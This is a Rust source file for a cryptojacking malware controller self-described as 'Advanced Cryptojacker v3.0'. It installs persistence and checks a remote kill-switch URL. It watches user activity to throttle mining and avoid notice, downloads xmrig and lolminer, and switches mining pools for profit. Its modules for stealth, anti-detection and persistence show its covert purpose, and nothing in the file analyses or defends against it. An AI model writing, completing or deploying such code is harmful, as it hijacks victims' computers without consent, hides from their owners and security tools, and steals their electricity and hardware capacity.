pub mod config;
pub mod system_profiler;
pub mod stealth_controller;
pub mod miner_manager;
pub mod profit_optimizer;
pub mod persistence_manager;
pub mod anti_detection;
pub mod logger;
pub mod errors;

use std::time::Duration;
use tokio::time;
use anyhow::Result;
use log::{info, error};

use crate::system_profiler::SystemProfiler;
use crate::stealth_controller::StealthController;
use crate::miner_manager::MinerManager;
use crate::profit_optimizer::ProfitOptimizer;
use crate::persistence_manager::PersistenceManager;
use crate::anti_detection::AntiDetection;
use crate::logger::init_logger;
use crate::errors::CryptojackerError;

#[derive(Debug)]
struct CryptojackerController {
    config: config::MinerConfig,
    system_info: serde_json::Value,
    miner_manager: MinerManager,
    profit_optimizer: ProfitOptimizer,
    stealth_controller: StealthController,
    running: bool,
    stats: serde_json::Value,
    current_miner: Option<String>,
    current_pool: Option<serde_json::Value>,
}

impl CryptojackerController {
    async fn new() -> Result<Self, CryptojackerError> {
        let config = config::MinerConfig::load()?;
        init_logger();

        let system_info = SystemProfiler::get_system_info().await?;
        let miner_manager = MinerManager::new(config.clone()).await?;
        let profit_optimizer = ProfitOptimizer::new(config.clone()).await?;
        let stealth_controller = StealthController::new(config.clone()).await?;

        let stats = serde_json::json!({
            "start_time": chrono::Utc::now().to_rfc3339(),
            "total_mining_time": 0,
            "estimated_earnings": 0.0,
            "algorithm_switches": 0,
            "detection_avoidances": 0
        });

        info!("Cryptojacker controller initialized successfully");

        Ok(Self {
            config,
            system_info,
            miner_manager,
            profit_optimizer,
            stealth_controller,
            running: true,
            stats,
            current_miner: None,
            current_pool: None,
        })
    }

    async fn run(&mut self) -> Result<(), CryptojackerError> {
        info!("Starting Advanced Cryptojacker v3.0");
        info!("Detected System: {}", self.system_info["cpu"]["brand"]);

        // Install persistence
        info!("Installing persistence...");
        let persistence_manager = PersistenceManager::new(self.config.clone());
        if persistence_manager.install().await? {
            info!("Persistence installed successfully");
        } else {
            log::warn!("Persistence installation failed or disabled");
        }

        // Main loop
        while self.running {
            // Check safety
            if !AntiDetection::check_safety(self.config.kill_switch_url()).await? {
                error!("Safety check failed, stopping...");
                self.stop().await?;
                break;
            }

            // Check if user is active
            let user_active = self.stealth_controller.check_user_activity().await?;

            if user_active {
                // User is active - reduce mining
                info!("User active, reducing mining intensity");
                self.adjust_mining_intensity(user_active).await?;
            } else {
                // User is idle - full mining
                info!("User idle, optimizing mining");
                self.optimize_mining().await?;
            }

            // Check for profit switching
            if self.profit_optimizer.should_switch().await? {
                info!("Switching to more profitable algorithm");
                self.switch_algorithm().await?;
            }

            // Update statistics
            self.update_statistics().await?;

            // Sleep before next check
            time::sleep(Duration::from_secs(self.config.check_interval())).await;
        }

        Ok(())
    }

    async fn optimize_mining(&mut self) -> Result<(), CryptojackerError> {
        // Calculate best pool
        let best_pool = self.profit_optimizer.calculate_best_pool(&self.system_info).await?;

        // If pool changed, restart miner
        if self.current_pool != Some(best_pool.clone()) {
            info!("Switching to {} on {}", best_pool["algo"], best_pool["url"]);

            // Stop current miner
            if self.current_miner.is_some() {
                self.miner_manager.stop_all_miners().await?;
            }

            // Start new miner
            self.start_mining(&best_pool).await?;
            self.current_pool = Some(best_pool);
            if let Some(stats) = self.stats.as_object_mut() {
                if let Some(switches) = stats.get_mut("algorithm_switches").and_then(|v| v.as_i64()) {
                    stats["algorithm_switches"] = (switches + 1).into();
                }
            }
        }

        Ok(())
    }

    async fn start_mining(&mut self, pool_config: &serde_json::Value) -> Result<(), CryptojackerError> {
        // Determine which miner to use based on algorithm
        let miner_name = self.select_miner(&pool_config["algo"]);

        // Download miner if needed
        let miner_path = self.miner_manager.download_miner(&miner_name).await?;
        if miner_path.is_none() {
            error!("Failed to download {}", miner_name);
            return Ok(());
        }

        // Create config
        let (cpu_usage, gpu_usage) = self.stealth_controller.calculate_optimal_usage().await?;
        let config_path = self.miner_manager.create_config_file(pool_config, cpu_usage, gpu_usage).await?;

        // Start mining
        self.miner_manager.start_miner(&miner_name, &config_path).await?;
        self.current_miner = Some(miner_name);

        Ok(())
    }

    fn select_miner(&self, algo: &serde_json::Value) -> String {
        match algo.as_str() {
            Some("rx/0") => "xmrig".to_string(),
            Some("ethash") => "lolminer".to_string(),
            Some("kawpow") => "lolminer".to_string(),
            _ => "xmrig".to_string(),
        }
    }

    async fn adjust_mining_intensity(&mut self, _user_active: bool) -> Result<(), CryptojackerError> {
        // Adjust mining based on user activity
        // Implementation would reduce CPU/GPU usage
        Ok(())
    }

    async fn switch_algorithm(&mut self) -> Result<(), CryptojackerError> {
        // Switch to more profitable algorithm
        // Implementation would calculate and switch
        Ok(())
    }

    async fn update_statistics(&mut self) -> Result<(), CryptojackerError> {
        // Update mining statistics
        // Implementation would track earnings, time, etc.
        Ok(())
    }

    async fn stop(&mut self) -> Result<(), CryptojackerError> {
        info!("Shutting down...");
        self.running = false;
        self.miner_manager.stop_all_miners().await?;
        Ok(())
    }
}

#[tokio::main]
async fn main() -> Result<()> {
    let mut controller = CryptojackerController::new().await?;
    controller.run().await?;
    Ok(())
}